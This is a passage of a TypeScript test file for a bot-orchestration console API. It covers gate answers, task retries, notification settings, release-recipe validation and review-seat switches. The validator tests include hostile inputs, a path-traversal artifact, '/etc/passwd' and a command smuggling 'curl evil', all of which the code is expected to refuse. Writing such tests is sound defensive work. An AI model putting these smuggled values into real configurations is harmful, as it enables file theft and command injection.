      botId: 'bot-builder',
      kind: 'implement',
      state: 'paused',
      subjectRef: 'openadlc#27',
      repoId: 'repo-openadlc',
      leaseId: 'lease-27',
      branch: 'agent/builder/27-issue-27',
      createdAt: '2026-10-22T00:00:00.000Z',
    };
    let gate: Record<string, unknown>;
    let release: () => void;
    let order: string[];
    const comment = vi.fn();
    const removeLabel = vi.fn(async () => void order.push('needs-human off'));
    const resume = vi.fn(async (taskId: string) => void order.push(`resume ${taskId}`));
    let server: Server;
    let url: string;

    beforeEach(async () => {
      order = [];
      gate = { id: 'gate-27', taskId: 'task-27', threadId: 'thread-27', question: 'Per round or per task?', options: ['per round', 'per task'], state: 'open', answer: null, answeredBy: null, addedNeedsHuman: true };
      vi.mocked(threads.getGate).mockImplementation(async () => ({ ...gate }) as never);
      vi.mocked(threads.answerGate).mockImplementation((async (_id: string, answer: string, answeredBy: string) => {
        if (gate.state !== 'open') return null;
        gate = { ...gate, state: 'answered', answer, answeredBy };
        return { ...gate };
      }) as never);
      vi.mocked(tasks.getTask).mockImplementation(async () => ({ ...TASK }) as never);
      vi.mocked(repos.listRepos).mockImplementation((async () => [{ id: 'repo-openadlc', name: 'openadlc', fullName: 'janedoe/openadlc' }]) as never);
      vi.mocked(bots.getBotById).mockImplementation(async () => ({ id: 'bot-builder', name: 'builder' }) as never);
      vi.mocked(threads.listOpenGatesOnSubject).mockImplementation(async () => [{ ...gate }] as never);
      // GitHub's comment takes as long as the test says.
      comment.mockReset().mockImplementation(
        () =>
          new Promise((resolve) => {
            release = () => {
              order.push('answer posted');
              resolve({ htmlUrl: 'https://github.com/janedoe/openadlc/issues/27#issuecomment-1' });
            };
          }),
      );
      removeLabel.mockClear();
      resume.mockClear();
      asBot.mockReset().mockImplementation(async () => ({ getIssue: async () => ({ state: 'open', labels: ['needs-human'] }), comment, removeLabel }));

      const { HostdClient } = await import('./hostd-client.js');
      const { registerConsoleApi } = await import('./api.js');
      const { Gates } = await import('./gates.js');
      const { Router } = await import('./router.js');
      const router = new Router();
      registerConsoleApi(router, {
        afterwards,
        config: {} as never,
        hostd: new HostdClient('http://127.0.0.1:1', 'secret'),
        actors: { asBot } as never,
        invitations: {} as never,
        automation: {} as never,
        gates: new Gates({ asBot } as never),
        taskService: { resume } as never,
        threadStream: { subscribe: () => () => undefined, watching: 0 } as never,
        onboarding: {} as never,
        webhookSetup: {} as never,
        repoSetup: {} as never,
      });
      server = createServer((request, response) => void router.handle(request, response));
      await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
      url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
    });

    afterEach(async () => {
      release?.();
      await afterwards.settled();
      await new Promise<void>((resolve) => server.close(() => resolve()));
    });

    /** The route's answer, or `waiting` when it is still waiting after a second. */
    const answer = async (text: string): Promise<{ status: number; body: Record<string, unknown> } | 'waiting'> => {
      const asked = fetch(`${url}/v1/gates/gate-27/answer`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ answer: text }),
      }).then(async (response) => ({ status: response.status, body: (await response.json()) as Record<string, unknown> }));
      return Promise.race([asked, new Promise<'waiting'>((resolve) => setTimeout(() => resolve('waiting'), 1000))]);
    };

    it('answers once the question is claimed, before its comment is on GitHub, and resumes the task after it', async () => {
      const answered = await answer('per round');

      expect(answered).toEqual({ status: 200, body: { answer: 'per round', taskId: 'task-27' } });
      // The answer is the record: in the thread already, as the person's.
      expect(vi.mocked(threads.addMessage)).toHaveBeenCalledWith(expect.objectContaining({ threadId: 'thread-27', kind: 'you', text: 'per round' }));
      await vi.waitFor(() => expect(comment).toHaveBeenCalledTimes(1));
      expect(resume).not.toHaveBeenCalled();

      release();
      await afterwards.settled();
      // A resumed session reads the answer from the issue, so it goes on once that is posted.
      expect(order).toEqual(['answer posted', 'needs-human off', 'resume task-27']);
    });

    it('says in the thread what GitHub would not take after the answer, and still goes on', async () => {
      comment.mockReset().mockRejectedValue(new Error('GitHub answered 502'));

      expect(await answer('per round')).toMatchObject({ status: 200 });
      await afterwards.settled();

      expect(vi.mocked(threads.addMessage)).toHaveBeenCalledWith(
        expect.objectContaining({ threadId: 'thread-27', kind: 'sys', text: expect.stringContaining('the answer was not posted'), note: 'GitHub answered 502' }),
      );
      expect(resume).toHaveBeenCalledWith('task-27');
    });

    it('takes the same answer pressed twice as the one it gave, and posts and resumes once', async () => {
      expect(await answer('per round')).toMatchObject({ status: 200 });
      release();
      await afterwards.settled();

      expect(await answer('per round')).toEqual({ status: 200, body: { answer: 'per round', taskId: null, again: true } });
      await afterwards.settled();

      expect(comment).toHaveBeenCalledTimes(1);
      expect(resume).toHaveBeenCalledTimes(1);
    });

    it('says an answer stopped its task, when it did, so the card does not say it goes on', async () => {
      // An answer on work whose issue has closed stops the task instead.
      let state = 'paused';
      vi.mocked(tasks.getTask).mockImplementation(async () => ({ ...TASK, state }) as never);
      vi.mocked(tasks.updateTaskState).mockImplementation((async (_id: string, to: string) => ((state = to), { ...TASK, state })) as never);
      asBot.mockReset().mockImplementation(async () => ({ getIssue: async () => ({ state: 'closed', labels: [] }), comment: vi.fn(async () => ({ htmlUrl: 'u' })), removeLabel }));

      expect(await answer('per round')).toEqual({ status: 200, body: { answer: 'per round', taskId: 'task-27', ended: true } });
    });

    it('refuses another answer to a question already answered, saying who answered it', async () => {
      expect(await answer('per round')).toMatchObject({ status: 200 });

      const other = await answer('per task');

      expect(other).toMatchObject({ status: 409, body: { error: expect.stringContaining('that question was answered already') } });
    });
  });

  describe('Try again', () => {
    const FAILED_REVIEW = {
      id: 'task-31',
      botId: 'bot-iris',
      kind: 'review',
      state: 'failed',
      subjectType: 'pr',
      subjectRef: 'openadlc#31',
      repoId: 'repo-openadlc',
      leaseId: null,
      branch: 'agent/builder/27-issue-27',
      skill: 'pr-review',
      createdAt: '2026-10-22T00:00:00.000Z',
    };
    let onSubject: Record<string, unknown>[];
    let started: () => void;

    beforeEach(() => {
      onSubject = [{ ...FAILED_REVIEW }];
      vi.mocked(tasks.getTask).mockImplementation(async () => ({ ...FAILED_REVIEW }) as never);
      vi.mocked(tasks.listTasksOnSubjects).mockImplementation(async () => onSubject as never);
      vi.mocked(bots.getBotById).mockImplementation(async () => ({ id: 'bot-iris', name: 'irisexampleco' }) as never);
      vi.mocked(repos.listRepos).mockImplementation((async () => [{ id: 'repo-openadlc', name: 'openadlc', fullName: 'janedoe/openadlc' }]) as never);
      vi.mocked(audit).mockClear();
      // The row is recorded at once; reading its context and hostd's start
      // take as long as the test says.
      open.mockReset().mockImplementation(async (input: Record<string, unknown>) => {
        (input.recorded as (task: { taskId: string; bot: string }) => void)({ taskId: 'task-90', bot: 'irisexampleco' });
        await new Promise<void>((resolve) => (started = resolve));
        return { taskId: 'task-90', session: 's' };
      });
    });

    const retry = () => fetch(`${bridgeUrl}/v1/tasks/task-31/retry`, { method: 'POST' });
    const retried = () => vi.mocked(audit).mock.calls.filter(([entry]) => entry.action === 'task.retried');

    it('answers once the new task is recorded, before hostd has started it', async () => {
      const response = await retry();

      expect(response.status).toBe(200);
      expect(await response.json()).toEqual({ retried: 'task-31', task: { taskId: 'task-90', session: null }, bot: 'irisexampleco', starting: true });
      expect(retried()).toEqual([]);

      started();
      await afterwards.settled();
      expect(retried()).toEqual([[expect.objectContaining({ payload: expect.objectContaining({ retried: 'task-31', task: 'task-90' }) })]]);
    });

    it('says in the thread when the start fails after the answer', async () => {
      open.mockReset().mockImplementation(async (input: Record<string, unknown>) => {
        (input.recorded as (task: { taskId: string; bot: string }) => void)({ taskId: 'task-90', bot: 'irisexampleco' });
        throw new Error('irisexampleco was not started: every host is running all the tasks it has room for');
      });

      expect((await retry()).status).toBe(200);
      await afterwards.settled();

      expect(vi.mocked(threads.addMessage)).toHaveBeenCalledWith(
        expect.objectContaining({ kind: 'sys', text: 'Starting it again did not finish', note: expect.stringContaining('every host is running all the tasks') }),
      );
    });

    it('still refuses before it answers', async () => {
      stored.intakeBusy = true;

      const response = await retry();

      expect(response.status).toBe(409);
      expect(open).not.toHaveBeenCalled();
    });

    it('writes a build’s lease in a task and its one continuation before it answers, so a crash after loses neither', async () => {
      // Without the claim, a bridge that ended after the answer let the sweep
      // give a build gone on from its branch a third try.
      const { retryDepsFor } = await import('./api.js');
      const { startBuild } = await import('./build-start.js');
      vi.mocked(startBuild).mockImplementationOnce(async (deps, input) => deps.taskService.open({ bot: 'builder', kind: 'implement', branch: input.continueBranch } as never));
      let answered: (row: { taskId: string; bot: string }) => void = () => undefined;
      const told = new Promise<{ taskId: string; bot: string }>((resolve) => (answered = resolve));
      const deps = retryDepsFor({ taskService: { open } as never, automation: {} as never }, answered);

      const building = deps.startBuild({ leaseId: 'lease-9', continueBranch: 'agent/builder/9-issue-9' } as never);
      expect(await told).toEqual({ taskId: 'task-90', bot: 'irisexampleco' });

      expect(vi.mocked(leases.setLeaseState)).toHaveBeenCalledWith('lease-9', 'in_task');
      expect(vi.mocked(tasks.claimAutoRetry)).toHaveBeenCalledWith('task-90');
      started();
      await building;
    });

    it('starts nothing twice when pressed twice', async () => {
      expect((await retry()).status).toBe(200);
      onSubject = [{ ...FAILED_REVIEW }, { ...FAILED_REVIEW, id: 'task-90', state: 'queued' }];

      const again = await retry();

      expect(again.status).toBe(409);
      expect(open).toHaveBeenCalledTimes(1);
      started();
    });
  });
});

describe('Settings → Notifications', () => {
  let notifyStore: ReturnType<typeof import('./notify.js').memoryNotifyStore>;
  let notifyUrl: string;
  let stopNotifications: () => void;
  let RETIRED: string;

  beforeEach(async () => {
    const { memoryNotifyStore, Notifier, RETIRED_CHANNEL_REFUSAL } = await import('./notify.js');
    const { registerConsoleApi } = await import('./api.js');
    const { Router } = await import('./router.js');
    RETIRED = RETIRED_CHANNEL_REFUSAL;
    notifyStore = memoryNotifyStore();
    vi.mocked(audit).mockClear();
    const notifier = new Notifier({ consoleUrl: 'http://127.0.0.1:47300' } as never, notifyStore);
    const router = new Router();
    stopNotifications = registerConsoleApi(router, {
      ...apiDeps,
      config: { consoleUrl: 'http://127.0.0.1:47300' } as never,
      notifier,
    });
    await new Promise<void>((resolve) => bridge.close(() => resolve()));
    bridge = createServer((request, response) => void router.handle(request, response));
    await new Promise<void>((resolve) => bridge.listen(0, '127.0.0.1', resolve));
    notifyUrl = `http://127.0.0.1:${(bridge.address() as AddressInfo).port}/v1/settings/notifications`;
  });

  afterEach(() => {
    stopNotifications();
  });

  const put = (body: unknown) => fetch(notifyUrl, { method: 'PUT', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
  const patch = (body: unknown) =>
    fetch(notifyUrl.replace('/settings/notifications', '/install'), { method: 'PATCH', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });

  it('saves the switches, shows them back, and audits only them', async () => {
    const response = await put({ switches: { cap_warning: false } });
    expect(response.status).toBe(200);
    expect(await response.json()).toEqual({ switches: expect.objectContaining({ cap_warning: false, gate_opened: true }) });
    expect(JSON.parse(notifyStore.settings.notifyKinds!)).toEqual({ cap_warning: false });
    expect(vi.mocked(audit)).toHaveBeenCalledWith(
      expect.objectContaining({ action: 'settings.notifications_changed', payload: { switches: expect.objectContaining({ cap_warning: false }) } }),
    );
    const view = (await (await fetch(notifyUrl)).json()) as Record<string, unknown>;
    expect(Object.keys(view)).toEqual(['switches']);
  });

  it('refuses a body that still names ntfy, Slack or a webhook, says what to do instead, and writes nothing', async () => {
    for (const body of [{ kind: 'slack', target: 'https://hooks.slack.com/services/T/B/x' }, { server: 'https://ntfy.sh' }, { target: 'x', switches: { cap_warning: false } }]) {
      const response = await put(body);
      expect(response.status).toBe(400);
      expect(((await response.json()) as { error: string }).error).toBe(RETIRED);
    }
    expect(notifyStore.settings).toEqual({});
    expect(vi.mocked(audit)).not.toHaveBeenCalled();
  });

  it('asks for the switches when the body has none', async () => {
    expect((await put(null)).status).toBe(400);
    expect((await put({})).status).toBe(400);
  });

  it('answers the old Send a test 410, with what to do instead', async () => {
    const response = await fetch(`${notifyUrl}/test`, { method: 'POST' });
    expect(response.status).toBe(410);
    expect(await response.json()).toMatchObject({ error: RETIRED, code: 'retired' });
  });

  it('refuses the retired settings through PATCH /v1/install in the same words, before calling them unknown', async () => {
    for (const key of ['notifyTransport', 'personNotify']) {
      const response = await patch({ [key]: JSON.stringify({ kind: 'slack', setAt: 'x', setBy: 'x' }) });
      expect(response.status).toBe(400);
      expect(((await response.json()) as { error: string }).error).toBe(RETIRED);
    }
    const kinds = await patch({ notifyKinds: '{}' });
    expect(kinds.status).toBe(400);
    expect(((await kinds.json()) as { error: string }).error).toContain('PUT /v1/settings/notifications');
  });
});

describe('a repository’s release recipe, as an admin sets it (#343)', () => {
  const recipe = { command: 'make release', artifact: 'build/App.zip', versionFile: 'Config/Version.xcconfig', versionKey: 'MARKETING_VERSION' };

  it('reads a recipe, with the defaults filled in, and null or an empty command as none', async () => {
    const { releaseSettingFrom } = await import('./api.js');
    expect(releaseSettingFrom(recipe)).toEqual({ ...recipe, releaseRepo: null, timeoutMinutes: 180, manifestAsset: null });
    expect(releaseSettingFrom({ ...recipe, manifestAsset: 'app-manifest.json' })).toMatchObject({ manifestAsset: 'app-manifest.json' });
    expect(releaseSettingFrom({ ...recipe, manifestAsset: '' })).toMatchObject({ manifestAsset: null });
    expect(releaseSettingFrom({ ...recipe, releaseRepo: 'acme/app-releases', timeoutMinutes: 1440 })).toMatchObject({ releaseRepo: 'acme/app-releases', timeoutMinutes: 1440 });
    expect(releaseSettingFrom(null)).toBeNull();
    expect(releaseSettingFrom({ ...recipe, command: '  ' })).toBeNull();
  });

  it.each([
    ['a .. in the artifact', { artifact: '../secrets/key' }, /no empty, \. or \.\. part/],
    ['an absolute artifact', { artifact: '/etc/passwd' }, /take off the leading \//],
    ['a home-relative version file', { versionFile: '~/VERSION' }, /take off the leading ~/],
    ['a backslash', { artifact: 'build\\App.zip' }, /backslash/],
    ['no artifact', { artifact: undefined }, /release\.artifact is a path/],
    ['a multi-line command', { command: 'make release\ncurl evil' }, /one line/],
    ['a timeout of 0', { timeoutMinutes: 0 }, /1 to 1440/],
    ['a timeout of 1441', { timeoutMinutes: 1441 }, /1 to 1440/],
    ['a bad release repository', { releaseRepo: 'not a repo' }, /owner\/name/],
    ['a key with a space', { versionKey: 'MARKETING VERSION' }, /versionKey/],
    ['a manifest asset with a slash (#344)', { manifestAsset: 'dir/manifest.json' }, /release\.manifestAsset is the name of the signed manifest asset/],
    ['a manifest asset with a space (#344)', { manifestAsset: 'my manifest.json' }, /release\.manifestAsset is the name/],
    ['a manifest asset named as the artifact (#344)', { manifestAsset: 'App.zip' }, /must differ from the artifact's name, App\.zip/],
    ['an artifact named as the default manifest (#344)', { artifact: 'dist/manifest.json' }, /must differ from the artifact's name, manifest\.json/],
  ])('refuses %s, saying what to write', async (_name, change, said) => {
    const { releaseSettingFrom } = await import('./api.js');
    expect(() => releaseSettingFrom({ ...recipe, ...change })).toThrow(said);
  });
});

describe('a review seat on the crew list, for its switch in Settings → Crew', () => {
  const CREW = [
    { id: 'bot-lead', name: 'tessexampleco', slot: 'lead-reviewer', role: 'review_lead' },
    { id: 'bot-second', name: 'ottoexampleco', slot: 'second-reviewer', role: 'review_second' },
    { id: 'bot-security', name: 'cipherexampleco', slot: 'security-reviewer', role: 'review_security' },
    { id: 'bot-sre', name: 'sre', slot: 'sre', role: 'sre' },
    { id: 'bot-builder', name: 'openadlc-atlas-janedoe', slot: 'builder', role: 'implement' },
  ];

  beforeEach(() => {
    vi.mocked(bots.listBots).mockResolvedValueOnce(CREW as never);
    vi.mocked(tasks.listTasks).mockResolvedValue([] as never);
    Object.assign(sessions, { listSessions: vi.fn(async () => []) });
    Object.assign(credentials, { getCredential: vi.fn(async () => ({ status: 'active', tokenExpiresAt: null })) });
    // This repository's review.yaml.
    Object.assign(apiDeps.config, {
      review: reviewRulesSchema.parse({
        reviewers: [
          { seat: 'lead-reviewer', lens: 'lead', lead: true },
          { seat: 'second-reviewer', lens: 'second' },
          { seat: 'security-reviewer', lens: 'security', trigger: { labels: ['touches:security'] } },
          { seat: 'sre', lens: 'workflows', trigger: { paths: ['infra/'] } },
        ],
      }),
    });
    stored.settings.reviewSeatsOff = JSON.stringify({ sre: { off: true, by: 'jane@example.com', at: '2026-12-09T10:00:00Z' } });
  });

  afterEach(() => {
    delete (apiDeps.config as { review?: unknown }).review;
    delete stored.settings.reviewSeatsOff;
    vi.mocked(tasks.listTasks).mockReset();
  });

  it('makes the second reviewer and the SRE switchable, and says who switched one off', async () => {
    const body = (await (await fetch(`${bridgeUrl}/v1/bots`)).json()) as { bots: { slot: string; reviewSeat: Record<string, unknown> | null }[] };
    const seat = Object.fromEntries(body.bots.map((bot) => [bot.slot, bot.reviewSeat]));
    expect(seat['lead-reviewer']).toMatchObject({ seat: 'lead-reviewer', switchable: false, off: false });
    expect(seat['security-reviewer']).toMatchObject({ switchable: false });
    expect(seat['second-reviewer']).toEqual({ seat: 'second-reviewer', switchable: true, off: false, by: null, at: null });
    expect(seat.sre).toEqual({ seat: 'sre', switchable: true, off: true, by: 'jane@example.com', at: '2026-12-09T10:00:00Z' });
    expect(seat.builder).toBeNull();
  });
});
